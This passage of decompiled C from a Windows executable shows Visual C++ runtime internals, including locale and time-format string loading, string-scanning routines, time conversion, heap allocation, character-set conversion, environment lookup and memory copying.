  uint uVar30;
  uint uVar31;
  uint uVar32;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  uint uVar36;
  uint uVar37;
  uint uVar38;
  uint uVar39;
  uint uVar40;
  uint uVar41;
  uint uVar42;
  uint uVar43;
  char *pcVar44;
  
  uVar40 = (uint)DAT_0042db9e;
  pcVar44 = (char *)(uint)DAT_0042dba0;
  if (param_1 == (char *)0x0) {
    return 0xffffffff;
  }
  uVar1 = FUN_00418490(1,uVar40,0x31,param_1 + 4);
  uVar2 = FUN_00418490(1,uVar40,0x32,param_1 + 8);
  uVar3 = FUN_00418490(1,uVar40,0x33,param_1 + 0xc);
  uVar4 = FUN_00418490(1,uVar40,0x34,param_1 + 0x10);
  uVar5 = FUN_00418490(1,uVar40,0x35,param_1 + 0x14);
  uVar6 = FUN_00418490(1,uVar40,0x36,param_1 + 0x18);
  uVar7 = FUN_00418490(1,uVar40,0x37,param_1);
  uVar8 = FUN_00418490(1,uVar40,0x2a,param_1 + 0x20);
  uVar9 = FUN_00418490(1,uVar40,0x2b,param_1 + 0x24);
  uVar10 = FUN_00418490(1,uVar40,0x2c,param_1 + 0x28);
  uVar11 = FUN_00418490(1,uVar40,0x2d,param_1 + 0x2c);
  uVar12 = FUN_00418490(1,uVar40,0x2e,param_1 + 0x30);
  uVar13 = FUN_00418490(1,uVar40,0x2f,param_1 + 0x34);
  uVar14 = FUN_00418490(1,uVar40,0x30,param_1 + 0x1c);
  uVar15 = FUN_00418490(1,uVar40,0x44,param_1 + 0x38);
  uVar16 = FUN_00418490(1,uVar40,0x45,param_1 + 0x3c);
  uVar17 = FUN_00418490(1,uVar40,0x46,param_1 + 0x40);
  uVar18 = FUN_00418490(1,uVar40,0x47,param_1 + 0x44);
  uVar19 = FUN_00418490(1,uVar40,0x48,param_1 + 0x48);
  uVar20 = FUN_00418490(1,uVar40,0x49,param_1 + 0x4c);
  uVar21 = FUN_00418490(1,uVar40,0x4a,param_1 + 0x50);
  uVar22 = FUN_00418490(1,uVar40,0x4b,param_1 + 0x54);
  uVar23 = FUN_00418490(1,uVar40,0x4c,param_1 + 0x58);
  uVar24 = FUN_00418490(1,uVar40,0x4d,param_1 + 0x5c);
  uVar25 = FUN_00418490(1,uVar40,0x4e,param_1 + 0x60);
  uVar26 = FUN_00418490(1,uVar40,0x4f,param_1 + 100);
  uVar27 = FUN_00418490(1,uVar40,0x38,param_1 + 0x68);
  uVar28 = FUN_00418490(1,uVar40,0x39,param_1 + 0x6c);
  uVar29 = FUN_00418490(1,uVar40,0x3a,param_1 + 0x70);
  uVar30 = FUN_00418490(1,uVar40,0x3b,param_1 + 0x74);
  uVar31 = FUN_00418490(1,uVar40,0x3c,param_1 + 0x78);
  uVar32 = FUN_00418490(1,uVar40,0x3d,param_1 + 0x7c);
  uVar33 = FUN_00418490(1,uVar40,0x3e,param_1 + 0x80);
  uVar34 = FUN_00418490(1,uVar40,0x3f,param_1 + 0x84);
  uVar35 = FUN_00418490(1,uVar40,0x40,param_1 + 0x88);
  uVar36 = FUN_00418490(1,uVar40,0x41,param_1 + 0x8c);
  uVar37 = FUN_00418490(1,uVar40,0x42,param_1 + 0x90);
  uVar38 = FUN_00418490(1,uVar40,0x43,param_1 + 0x94);
  uVar39 = FUN_00418490(1,uVar40,0x28,param_1 + 0x98);
  uVar40 = FUN_00418490(1,uVar40,0x29,param_1 + 0x9c);
  uVar41 = FUN_00418490(1,(LCID)pcVar44,0x1f,param_1 + 0xa0);
  uVar42 = FUN_00418490(1,(LCID)pcVar44,0x20,param_1 + 0xa4);
  uVar43 = FUN_00416ef0(pcVar44,(int)param_1);
  return uVar1 | uVar2 | uVar3 | uVar4 | uVar5 | uVar6 | uVar7 | uVar8 | uVar9 | uVar10 | uVar11 |
         uVar12 | uVar13 | uVar14 | uVar15 | uVar16 | uVar17 | uVar18 | uVar19 | uVar20 | uVar21 |
         uVar22 | uVar23 | uVar24 | uVar25 | uVar26 | uVar27 | uVar28 | uVar29 | uVar30 | uVar31 |
         uVar32 | uVar33 | uVar34 | uVar35 | uVar36 | uVar37 | uVar38 | uVar39 | uVar40 | uVar41 |
         uVar42 | uVar43;
}



void __cdecl FUN_00416cb0(undefined4 *param_1)

{
  if (param_1 != (undefined4 *)0x0) {
    FUN_0040f5e0((undefined *)param_1[1]);
    FUN_0040f5e0((undefined *)param_1[2]);
    FUN_0040f5e0((undefined *)param_1[3]);
    FUN_0040f5e0((undefined *)param_1[4]);
    FUN_0040f5e0((undefined *)param_1[5]);
    FUN_0040f5e0((undefined *)param_1[6]);
    FUN_0040f5e0((undefined *)*param_1);
    FUN_0040f5e0((undefined *)param_1[8]);
    FUN_0040f5e0((undefined *)param_1[9]);
    FUN_0040f5e0((undefined *)param_1[10]);
    FUN_0040f5e0((undefined *)param_1[0xb]);
    FUN_0040f5e0((undefined *)param_1[0xc]);
    FUN_0040f5e0((undefined *)param_1[0xd]);
    FUN_0040f5e0((undefined *)param_1[7]);
    FUN_0040f5e0((undefined *)param_1[0xe]);
    FUN_0040f5e0((undefined *)param_1[0xf]);
    FUN_0040f5e0((undefined *)param_1[0x10]);
    FUN_0040f5e0((undefined *)param_1[0x11]);
    FUN_0040f5e0((undefined *)param_1[0x12]);
    FUN_0040f5e0((undefined *)param_1[0x13]);
    FUN_0040f5e0((undefined *)param_1[0x14]);
    FUN_0040f5e0((undefined *)param_1[0x15]);
    FUN_0040f5e0((undefined *)param_1[0x16]);
    FUN_0040f5e0((undefined *)param_1[0x17]);
    FUN_0040f5e0((undefined *)param_1[0x18]);
    FUN_0040f5e0((undefined *)param_1[0x19]);
    FUN_0040f5e0((undefined *)param_1[0x1a]);
    FUN_0040f5e0((undefined *)param_1[0x1b]);
    FUN_0040f5e0((undefined *)param_1[0x1c]);
    FUN_0040f5e0((undefined *)param_1[0x1d]);
    FUN_0040f5e0((undefined *)param_1[0x1e]);
    FUN_0040f5e0((undefined *)param_1[0x1f]);
    FUN_0040f5e0((undefined *)param_1[0x20]);
    FUN_0040f5e0((undefined *)param_1[0x21]);
    FUN_0040f5e0((undefined *)param_1[0x22]);
    FUN_0040f5e0((undefined *)param_1[0x23]);
    FUN_0040f5e0((undefined *)param_1[0x24]);
    FUN_0040f5e0((undefined *)param_1[0x25]);
    FUN_0040f5e0((undefined *)param_1[0x26]);
    FUN_0040f5e0((undefined *)param_1[0x27]);
    FUN_0040f5e0((undefined *)param_1[0x28]);
    FUN_0040f5e0((undefined *)param_1[0x29]);
    FUN_0040f5e0((undefined *)param_1[0x2a]);
  }
  return;
}



uint __cdecl FUN_00416ef0(char *param_1,int param_2)

{
  char *pcVar1;
  char cVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  undefined1 *puVar6;
  char *pcVar7;
  char *pcVar8;
  int local_8;
  int local_4;
  
  pcVar7 = param_1;
  local_4 = 0;
  local_8 = 0;
  uVar3 = FUN_00418490(0,(LCID)param_1,0x23,(char *)&local_4);
  uVar4 = FUN_00418490(0,(LCID)pcVar7,0x25,(char *)&local_8);
  uVar5 = FUN_00418490(1,(LCID)pcVar7,0x1e,(char *)&param_1);
  uVar5 = uVar3 | uVar4 | uVar5;
  if (uVar5 != 0) {
    return uVar5;
  }
  puVar6 = (undefined1 *)FUN_0040f650(0xd);
  *(undefined1 **)(param_2 + 0xa8) = puVar6;
  if (local_4 == 0) {
    *puVar6 = 0x68;
    pcVar7 = puVar6 + 1;
    if (local_8 == 0) goto LAB_00416f8c;
    *pcVar7 = 'h';
  }
  else {
    *puVar6 = 0x48;
    pcVar7 = puVar6 + 1;
    if (local_8 == 0) goto LAB_00416f8c;
    *pcVar7 = 'H';
  }
  pcVar7 = puVar6 + 2;
LAB_00416f8c:
  cVar2 = *param_1;
  pcVar8 = param_1;
  while (cVar2 != '\0') {
    *pcVar7 = cVar2;
    pcVar1 = pcVar8 + 1;
    pcVar7 = pcVar7 + 1;
    pcVar8 = pcVar8 + 1;
    cVar2 = *pcVar1;
  }
  *pcVar7 = 'm';
  pcVar8 = pcVar7 + 1;
  if (local_8 != 0) {
    *pcVar8 = 'm';
    pcVar8 = pcVar7 + 2;
  }
  cVar2 = *param_1;
  pcVar7 = param_1;
  while (cVar2 != '\0') {
    *pcVar8 = cVar2;
    pcVar1 = pcVar7 + 1;
    pcVar8 = pcVar8 + 1;
    pcVar7 = pcVar7 + 1;
    cVar2 = *pcVar1;
  }
  *pcVar8 = 's';
  pcVar8[1] = 's';
  pcVar8[2] = '\0';
  FUN_0040f5e0(param_1);
  return 0;
}



void __cdecl FUN_004171f0(char *param_1)

{
  char *pcVar1;
  char cVar2;
  char *pcVar3;
  
  cVar2 = *param_1;
  do {
    if (cVar2 == '\0') {
      return;
    }
    if ((cVar2 < '0') || ('9' < cVar2)) {
      pcVar3 = param_1;
      if (cVar2 != ';') goto LAB_00417206;
      do {
        *pcVar3 = pcVar3[1];
        pcVar1 = pcVar3 + 1;
        pcVar3 = pcVar3 + 1;
      } while (*pcVar1 != '\0');
    }
    else {
      *param_1 = cVar2 + -0x30;
LAB_00417206:
      param_1 = param_1 + 1;
    }
    cVar2 = *param_1;
  } while( true );
}



uint __cdecl FUN_00417320(int param_1)

{
  uint uVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  
  uVar15 = (uint)DAT_0042db94;
  if (param_1 == 0) {
    return 0xffffffff;
  }
  uVar1 = FUN_00418490(1,uVar15,0x15,(char *)(param_1 + 0xc));
  uVar2 = FUN_00418490(1,uVar15,0x14,(char *)(param_1 + 0x10));
  uVar3 = FUN_00418490(1,uVar15,0x16,(char *)(param_1 + 0x14));
  uVar4 = FUN_00418490(1,uVar15,0x17,(char *)(param_1 + 0x18));
  uVar5 = FUN_00418490(1,uVar15,0x18,(char *)(param_1 + 0x1c));
  FUN_004171f0(*(char **)(param_1 + 0x1c));
  uVar6 = FUN_00418490(1,uVar15,0x50,(char *)(param_1 + 0x20));
  uVar7 = FUN_00418490(1,uVar15,0x51,(char *)(param_1 + 0x24));
  uVar8 = FUN_00418490(0,uVar15,0x1a,(char *)(param_1 + 0x28));
  uVar9 = FUN_00418490(0,uVar15,0x19,(char *)(param_1 + 0x29));
  uVar10 = FUN_00418490(0,uVar15,0x54,(char *)(param_1 + 0x2a));
  uVar11 = FUN_00418490(0,uVar15,0x55,(char *)(param_1 + 0x2b));
  uVar12 = FUN_00418490(0,uVar15,0x56,(char *)(param_1 + 0x2c));
  uVar13 = FUN_00418490(0,uVar15,0x57,(char *)(param_1 + 0x2d));
  uVar14 = FUN_00418490(0,uVar15,0x52,(char *)(param_1 + 0x2e));
  uVar15 = FUN_00418490(0,uVar15,0x53,(char *)(param_1 + 0x2f));
  return uVar1 | uVar2 | uVar3 | uVar4 | uVar5 | uVar6 | uVar7 | uVar8 | uVar9 | uVar10 | uVar11 |
         uVar12 | uVar13 | uVar14 | uVar15;
}



void __cdecl FUN_00417470(int param_1)

{
  if ((param_1 != 0) && (*(undefined **)(param_1 + 0xc) != &DAT_0042dbe8)) {
    FUN_0040f5e0(*(undefined **)(param_1 + 0xc));
    FUN_0040f5e0(*(undefined **)(param_1 + 0x10));
    FUN_0040f5e0(*(undefined **)(param_1 + 0x14));
    FUN_0040f5e0(*(undefined **)(param_1 + 0x18));
    FUN_0040f5e0(*(undefined **)(param_1 + 0x1c));
    FUN_0040f5e0(*(undefined **)(param_1 + 0x20));
    FUN_0040f5e0(*(undefined **)(param_1 + 0x24));
  }
  return;
}



// Library Function - Single Match
//  _strcspn
// 
// Libraries: Visual Studio 1998 Debug, Visual Studio 1998 Release

size_t __cdecl _strcspn(char *_Str,char *_Control)

{
  byte bVar1;
  size_t sVar2;
  byte abStack_28 [32];
  
  abStack_28[0x1c] = 0;
  abStack_28[0x1d] = 0;
  abStack_28[0x1e] = 0;
  abStack_28[0x1f] = 0;
  abStack_28[0x18] = 0;
  abStack_28[0x19] = 0;
  abStack_28[0x1a] = 0;
  abStack_28[0x1b] = 0;
  abStack_28[0x14] = 0;
  abStack_28[0x15] = 0;
  abStack_28[0x16] = 0;
  abStack_28[0x17] = 0;
  abStack_28[0x10] = 0;
  abStack_28[0x11] = 0;
  abStack_28[0x12] = 0;
  abStack_28[0x13] = 0;
  abStack_28[0xc] = 0;
  abStack_28[0xd] = 0;
  abStack_28[0xe] = 0;
  abStack_28[0xf] = 0;
  abStack_28[8] = 0;
  abStack_28[9] = 0;
  abStack_28[10] = 0;
  abStack_28[0xb] = 0;
  abStack_28[4] = 0;
  abStack_28[5] = 0;
  abStack_28[6] = 0;
  abStack_28[7] = 0;
  abStack_28[0] = 0;
  abStack_28[1] = 0;
  abStack_28[2] = 0;
  abStack_28[3] = 0;
  while( true ) {
    bVar1 = *_Control;
    if (bVar1 == 0) break;
    _Control = _Control + 1;
    abStack_28[(int)(uint)bVar1 >> 3] = abStack_28[(int)(uint)bVar1 >> 3] | '\x01' << (bVar1 & 7);
  }
  sVar2 = 0xffffffff;
  do {
    sVar2 = sVar2 + 1;
    bVar1 = *_Str;
    if (bVar1 == 0) {
      return sVar2;
    }
    _Str = _Str + 1;
  } while ((abStack_28[(int)(uint)bVar1 >> 3] >> (bVar1 & 7) & 1) == 0);
  return sVar2;
}



// Library Function - Single Match
//  _strpbrk
// 
// Libraries: Visual Studio 1998 Debug, Visual Studio 1998 Release

char * __cdecl _strpbrk(char *_Str,char *_Control)

{
  byte bVar1;
  byte *pbVar2;
  byte abStack_28 [32];
  
  abStack_28[0x1c] = 0;
  abStack_28[0x1d] = 0;
  abStack_28[0x1e] = 0;
  abStack_28[0x1f] = 0;
  abStack_28[0x18] = 0;
  abStack_28[0x19] = 0;
  abStack_28[0x1a] = 0;
  abStack_28[0x1b] = 0;
  abStack_28[0x14] = 0;
  abStack_28[0x15] = 0;
  abStack_28[0x16] = 0;
  abStack_28[0x17] = 0;
  abStack_28[0x10] = 0;
  abStack_28[0x11] = 0;
  abStack_28[0x12] = 0;
  abStack_28[0x13] = 0;
  abStack_28[0xc] = 0;
  abStack_28[0xd] = 0;
  abStack_28[0xe] = 0;
  abStack_28[0xf] = 0;
  abStack_28[8] = 0;
  abStack_28[9] = 0;
  abStack_28[10] = 0;
  abStack_28[0xb] = 0;
  abStack_28[4] = 0;
  abStack_28[5] = 0;
  abStack_28[6] = 0;
  abStack_28[7] = 0;
  abStack_28[0] = 0;
  abStack_28[1] = 0;
  abStack_28[2] = 0;
  abStack_28[3] = 0;
  while( true ) {
    bVar1 = *_Control;
    if (bVar1 == 0) break;
    _Control = _Control + 1;
    abStack_28[(int)(uint)bVar1 >> 3] = abStack_28[(int)(uint)bVar1 >> 3] | '\x01' << (bVar1 & 7);
  }
  do {
    pbVar2 = (byte *)_Str;
    bVar1 = *pbVar2;
    if (bVar1 == 0) {
      return (char *)0x0;
    }
    _Str = (char *)(pbVar2 + 1);
  } while ((abStack_28[(int)(uint)bVar1 >> 3] >> (bVar1 & 7) & 1) == 0);
  return (char *)pbVar2;
}



int __cdecl FUN_00417830(int *param_1,int param_2)

{
  int iVar1;
  tm *ptVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  int *piVar6;
  
  piVar6 = param_1;
  uVar3 = param_1[5];
  if ((int)uVar3 < 0x45) {
    return -1;
  }
  if (0x8b < (int)uVar3) {
    return -1;
  }
  iVar4 = param_1[4];
  if ((iVar4 < 0) || (0xb < iVar4)) {
    uVar3 = uVar3 + iVar4 / 0xc;
    iVar4 = iVar4 % 0xc;
    param_1[4] = iVar4;
    if (iVar4 < 0) {
      uVar3 = uVar3 - 1;
      param_1[4] = iVar4 + 0xc;
    }
    if ((int)uVar3 < 0x45) {
      return -1;
    }
    if (0x8b < (int)uVar3) {
      return -1;
    }
  }
  iVar4 = (&DAT_0042c9d8)[param_1[4]];
  if (((uVar3 & 3) == 0) && (1 < param_1[4])) {
    iVar4 = iVar4 + 1;
  }
  iVar1 = param_1[3];
  iVar5 = uVar3 * 0x16d + -0x63df + iVar4 + ((int)(uVar3 - 1) >> 2);
  iVar4 = iVar5 + iVar1;
  if (iVar5 < 0) {
LAB_004178e0:
    if ((iVar1 < 0) && (-1 < iVar4)) {
      return -1;
    }
  }
  else {
    if ((-1 < iVar1) && (iVar4 < 0)) {
      return -1;
    }
    if (iVar5 < 0) goto LAB_004178e0;
  }
  iVar5 = iVar4 * 0x18;
  if (iVar4 != 0 && iVar5 / iVar4 != 0x18) {
    return -1;
  }
  iVar1 = param_1[2];
  iVar4 = iVar1 + iVar5;
  if (iVar5 < 0) {
LAB_0041792b:
    if ((iVar1 < 0) && (-1 < iVar4)) {
      return -1;
    }
  }
  else {
    if ((-1 < iVar1) && (iVar4 < 0)) {
      return -1;
    }
    if (iVar5 < 0) goto LAB_0041792b;
  }
  iVar5 = iVar4 * 0x3c;
  if (iVar4 != 0 && iVar5 / iVar4 != 0x3c) {
    return -1;
  }
  iVar1 = param_1[1];
  iVar4 = iVar1 + iVar5;
  if (iVar5 < 0) {
LAB_0041797a:
    if ((iVar1 < 0) && (-1 < iVar4)) {
      return -1;
    }
  }
  else {
    if ((-1 < iVar1) && (iVar4 < 0)) {
      return -1;
    }
    if (iVar5 < 0) goto LAB_0041797a;
  }
  iVar5 = iVar4 * 0x3c;
  if (iVar4 != 0 && iVar5 / iVar4 != 0x3c) {
    return -1;
  }
  iVar4 = *param_1;
  param_1 = (int *)(iVar4 + iVar5);
  if (-1 < iVar5) {
    if ((-1 < iVar4) && ((int)param_1 < 0)) {
      return -1;
    }
    if (-1 < iVar5) goto LAB_004179d8;
  }
  if ((iVar4 < 0) && (-1 < (int)param_1)) {
    return -1;
  }
LAB_004179d8:
  if (param_2 == 0) {
    ptVar2 = (tm *)FUN_004145c0((int *)&param_1);
    if (ptVar2 == (tm *)0x0) {
      return -1;
    }
  }
  else {
    FUN_00413e60();
    param_1 = (int *)((int)param_1 + DAT_0042bf10);
    ptVar2 = FUN_00410310((int *)&param_1);
    if (ptVar2 == (tm *)0x0) {
      return -1;
    }
    if ((0 < piVar6[8]) || ((piVar6[8] < 0 && (0 < ptVar2->tm_isdst)))) {
      param_1 = (int *)((int)param_1 + DAT_0042bf18);
      ptVar2 = FUN_00410310((int *)&param_1);
      for (iVar4 = 9; iVar4 != 0; iVar4 = iVar4 + -1) {
        *piVar6 = ptVar2->tm_sec;
        ptVar2 = (tm *)&ptVar2->tm_min;
        piVar6 = piVar6 + 1;
      }
      return (int)param_1;
    }
  }
  for (iVar4 = 9; iVar4 != 0; iVar4 = iVar4 + -1) {
    *piVar6 = ptVar2->tm_sec;
    ptVar2 = (tm *)&ptVar2->tm_min;
    piVar6 = piVar6 + 1;
  }
  return (int)param_1;
}



int * __cdecl FUN_00417bb0(int param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  uint dwBytes;
  int *piVar3;
  int *piVar4;
  
  dwBytes = param_2 * param_1;
  if (dwBytes < 0xffffffe1) {
    if (dwBytes == 0) {
      dwBytes = 0x10;
    }
    else {
      dwBytes = dwBytes + 0xf & 0xfffffff0;
    }
  }
  do {
    piVar3 = (int *)0x0;
    if (dwBytes < 0xffffffe1) {
      if (DAT_0042b9bc < dwBytes) {
LAB_00417c24:
        if (piVar3 != (int *)0x0) {
          return piVar3;
        }
      }
      else {
        FUN_004119f0(9);
        piVar3 = FUN_00411ed0(dwBytes >> 4);
        FUN_00411a70(9);
        if (piVar3 != (int *)0x0) {
          piVar4 = piVar3;
          for (uVar2 = dwBytes >> 2; uVar2 != 0; uVar2 = uVar2 - 1) {
            *piVar4 = 0;
            piVar4 = piVar4 + 1;
          }
          for (uVar2 = dwBytes & 3; uVar2 != 0; uVar2 = uVar2 - 1) {
            *(undefined1 *)piVar4 = 0;
            piVar4 = (int *)((int)piVar4 + 1);
          }
          goto LAB_00417c24;
        }
      }
      piVar3 = HeapAlloc(DAT_0042fe8c,8,dwBytes);
    }
    if ((piVar3 != (int *)0x0) || (DAT_0042d6fc == 0)) {
      return piVar3;
    }
    iVar1 = FUN_00412360(dwBytes);
    if (iVar1 == 0) {
      return (int *)0x0;
    }
  } while( true );
}



uint __cdecl FUN_00417d00(LPSTR param_1,LPCWSTR param_2,uint param_3)

{
  uint uVar1;
  bool bVar2;
  
  InterlockedIncrement((LONG *)&lpAddend_0042fe88);
  bVar2 = DAT_0042fe84 != 0;
  if (bVar2) {
    InterlockedDecrement((LONG *)&lpAddend_0042fe88);
    FUN_004119f0(0x13);
  }
  uVar1 = FUN_00417d80(param_1,param_2,param_3);
  if (!bVar2) {
    InterlockedDecrement((LONG *)&lpAddend_0042fe88);
    return uVar1;
  }
  FUN_00411a70(0x13);
  return uVar1;
}



uint __cdecl FUN_00417d80(LPSTR param_1,LPCWSTR param_2,uint param_3)

{
  char cVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  DWORD DVar5;
  DWORD *pDVar6;
  LPCWSTR pWVar7;
  int iVar8;
  BOOL local_4;
  
  uVar4 = param_3;
  pWVar7 = param_2;
  uVar2 = 0;
  local_4 = 0;
  if ((param_1 != (LPSTR)0x0) && (param_3 == 0)) {
    return uVar2;
  }
  if (param_1 == (LPSTR)0x0) {
    if (DAT_0042d718 == 0) {
      uVar4 = FUN_00410880(param_2);
      return uVar4;
    }
    iVar3 = WideCharToMultiByte(DAT_0042d728,0x220,param_2,-1,(LPSTR)0x0,0,(LPCSTR)0x0,&local_4);
    if ((iVar3 != 0) && (local_4 == 0)) {
      return iVar3 - 1;
    }
  }
  else if (DAT_0042d718 == 0) {
    if (param_3 == 0) {
      return 0;
    }
    while ((ushort)*pWVar7 < 0x100) {
      param_1[uVar2] = (CHAR)*pWVar7;
      if (*pWVar7 == L'\0') {
        return uVar2;
      }
      uVar2 = uVar2 + 1;
      pWVar7 = pWVar7 + 1;
      if (param_3 <= uVar2) {
        return uVar2;
      }
    }
  }
  else if (DAT_0042989c == 1) {
    iVar3 = 0;
    if (param_3 != 0) {
      iVar3 = FUN_00417f70(param_2,param_3);
    }
    uVar4 = WideCharToMultiByte(DAT_0042d728,0x220,pWVar7,iVar3,param_1,iVar3,(LPCSTR)0x0,&local_4);
    if ((uVar4 != 0) && (local_4 == 0)) {
      if (param_1[uVar4 - 1] != '\0') {
        return uVar4;
      }
      return uVar4 - 1;
    }
  }
  else {
    iVar3 = WideCharToMultiByte(DAT_0042d728,0x220,param_2,-1,param_1,param_3,(LPCSTR)0x0,&local_4);
    if (iVar3 == 0) {
      if ((local_4 == 0) && (DVar5 = GetLastError(), DVar5 == 0x7a)) {
        uVar2 = 0;
        if (uVar4 != 0) {
          do {
            iVar3 = WideCharToMultiByte(DAT_0042d728,0,pWVar7,1,(LPSTR)&param_2,DAT_0042989c,
                                        (LPCSTR)0x0,&local_4);
            if ((iVar3 == 0) || (local_4 != 0)) goto LAB_00417f56;
            if (uVar4 < iVar3 + uVar2) {
              return uVar2;
            }
            iVar8 = 0;
            if (0 < iVar3) {
              do {
                cVar1 = *(char *)((int)&param_2 + iVar8);
                param_1[uVar2] = cVar1;
                if (cVar1 == '\0') {
                  return uVar2;
                }
                iVar8 = iVar8 + 1;
                uVar2 = uVar2 + 1;
              } while (iVar8 < iVar3);
            }
            pWVar7 = pWVar7 + 1;
          } while (uVar2 < uVar4);
        }
        return uVar2;
      }
    }
    else if (local_4 == 0) {
      return iVar3 - 1;
    }
  }
LAB_00417f56:
  pDVar6 = FUN_004137e0();
  *pDVar6 = 0x2a;
  return 0xffffffff;
}



int __cdecl FUN_00417f70(short *param_1,int param_2)

{
  short *psVar1;
  int iVar2;
  
  psVar1 = param_1;
  iVar2 = param_2;
  if (param_2 != 0) {
    do {
      if (*psVar1 == 0) break;
      psVar1 = psVar1 + 1;
      iVar2 = iVar2 + -1;
    } while (iVar2 != 0);
    if ((iVar2 != 0) && (*psVar1 == 0)) {
      return ((int)psVar1 - (int)param_1 >> 1) + 1;
    }
  }
  return param_2;
}



int __cdecl FUN_00417fb0(byte *param_1)

{
  byte bVar1;
  int iVar2;
  uint uVar3;
  LPWSTR pWVar4;
  byte *pbVar5;
  int *piVar6;
  byte *pbVar7;
  
  if (((DAT_0042d664 != (int *)0x0) ||
      (((DAT_0042d66c == 0 || (iVar2 = FUN_00418860(), iVar2 == 0)) && (DAT_0042d664 != (int *)0x0))
      )) && (param_1 != (byte *)0x0)) {
    uVar3 = 0xffffffff;
    pbVar5 = (byte *)*DAT_0042d664;
    pbVar7 = param_1;
    do {
      if (uVar3 == 0) break;
      uVar3 = uVar3 - 1;
      bVar1 = *pbVar7;
      pbVar7 = pbVar7 + 1;
    } while (bVar1 != 0);
    pWVar4 = (LPWSTR)(~uVar3 - 1);
    piVar6 = DAT_0042d664;
    if (pbVar5 != (byte *)0x0) {
      do {
        uVar3 = 0xffffffff;
        pbVar7 = pbVar5;
        do {
          if (uVar3 == 0) break;
          uVar3 = uVar3 - 1;
          bVar1 = *pbVar7;
          pbVar7 = pbVar7 + 1;
        } while (bVar1 != 0);
        if (((pWVar4 < (LPWSTR)(~uVar3 - 1)) && (*(byte *)((int)pWVar4 + (int)pbVar5) == 0x3d)) &&
           (iVar2 = FUN_00418820(pbVar5,param_1,pWVar4), iVar2 == 0)) {
          return *piVar6 + 1 + (int)pWVar4;
        }
        pbVar5 = (byte *)piVar6[1];
        piVar6 = piVar6 + 1;
        if (pbVar5 == (byte *)0x0) {
          return 0;
        }
      } while( true );
    }
  }
  return 0;
}



undefined4 * __cdecl FUN_00418040(undefined4 *param_1,undefined4 *param_2,uint param_3)

{
  uint uVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  
  if ((param_2 < param_1) && (param_1 < (undefined4 *)(param_3 + (int)param_2))) {
    puVar3 = (undefined4 *)((param_3 - 4) + (int)param_2);
    puVar4 = (undefined4 *)((param_3 - 4) + (int)param_1);
    if (((uint)puVar4 & 3) == 0) {
      uVar1 = param_3 >> 2;
      uVar2 = param_3 & 3;
      if (7 < uVar1) {
        for (; uVar1 != 0; uVar1 = uVar1 - 1) {
          *puVar4 = *puVar3;
          puVar3 = puVar3 + -1;
          puVar4 = puVar4 + -1;
        }
        switch(uVar2) {
        case 0:
          return param_1;
        case 2:
          goto switchD_004181f7_caseD_2;
        case 3:
          goto switchD_004181f7_caseD_3;
        }
        goto switchD_004181f7_caseD_1;
      }
    }
    else {
      switch(param_3) {
      case 0:
        goto switchD_004181f7_caseD_0;
      case 1:
        goto switchD_004181f7_caseD_1;
      case 2:
        goto switchD_004181f7_caseD_2;
      case 3:
        goto switchD_004181f7_caseD_3;
      default:
        uVar1 = param_3 - ((uint)puVar4 & 3);
        switch((uint)puVar4 & 3) {
        case 1:
          uVar2 = uVar1 & 3;
          *(undefined1 *)((int)puVar4 + 3) = *(undefined1 *)((int)puVar3 + 3);
          puVar3 = (undefined4 *)((int)puVar3 + -1);
          uVar1 = uVar1 >> 2;
          puVar4 = (undefined4 *)((int)puVar4 - 1);
          if (7 < uVar1) {
            for (; uVar1 != 0; uVar1 = uVar1 - 1) {
              *puVar4 = *puVar3;
              puVar3 = puVar3 + -1;
              puVar4 = puVar4 + -1;
            }
            switch(uVar2) {
            case 0:
              return param_1;
            case 2:
              goto switchD_004181f7_caseD_2;
            case 3:
              goto switchD_004181f7_caseD_3;
            }
            goto switchD_004181f7_caseD_1;
          }
          break;
        case 2:
          uVar2 = uVar1 & 3;
          *(undefined1 *)((int)puVar4 + 3) = *(undefined1 *)((int)puVar3 + 3);
          uVar1 = uVar1 >> 2;
          *(undefined1 *)((int)puVar4 + 2) = *(undefined1 *)((int)puVar3 + 2);
          puVar3 = (undefined4 *)((int)puVar3 + -2);
          puVar4 = (undefined4 *)((int)puVar4 - 2);
          if (7 < uVar1) {
            for (; uVar1 != 0; uVar1 = uVar1 - 1) {
              *puVar4 = *puVar3;
              puVar3 = puVar3 + -1;
              puVar4 = puVar4 + -1;
            }
            switch(uVar2) {
            case 0:
              return param_1;
            case 2:
              goto switchD_004181f7_caseD_2;
            case 3:
              goto switchD_004181f7_caseD_3;
            }
            goto switchD_004181f7_caseD_1;
          }
          break;
        case 3:
          uVar2 = uVar1 & 3;
          *(undefined1 *)((int)puVar4 + 3) = *(undefined1 *)((int)puVar3 + 3);
          *(undefined1 *)((int)puVar4 + 2) = *(undefined1 *)((int)puVar3 + 2);
          uVar1 = uVar1 >> 2;
          *(undefined1 *)((int)puVar4 + 1) = *(undefined1 *)((int)puVar3 + 1);
          puVar3 = (undefined4 *)((int)puVar3 + -3);
          puVar4 = (undefined4 *)((int)puVar4 - 3);
          if (7 < uVar1) {
            for (; uVar1 != 0; uVar1 = uVar1 - 1) {
              *puVar4 = *puVar3;
              puVar3 = puVar3 + -1;
              puVar4 = puVar4 + -1;
            }
            switch(uVar2) {
            case 0:
              return param_1;
            case 2:
              goto switchD_004181f7_caseD_2;
            case 3:
              goto switchD_004181f7_caseD_3;
            }
            goto switchD_004181f7_caseD_1;
          }
        }
      }
    }
    switch(uVar1) {
    case 7:
      puVar4[7 - uVar1] = puVar3[7 - uVar1];
    case 6:
      puVar4[6 - uVar1] = puVar3[6 - uVar1];
    case 5:
      puVar4[5 - uVar1] = puVar3[5 - uVar1];
    case 4:
      puVar4[4 - uVar1] = puVar3[4 - uVar1];
    case 3:
      puVar4[3 - uVar1] = puVar3[3 - uVar1];
    case 2:
      puVar4[2 - uVar1] = puVar3[2 - uVar1];
    case 1:
      puVar4[1 - uVar1] = puVar3[1 - uVar1];
      puVar3 = puVar3 + -uVar1;
      puVar4 = puVar4 + -uVar1;
    }
    switch(uVar2) {
    case 1:
switchD_004181f7_caseD_1:
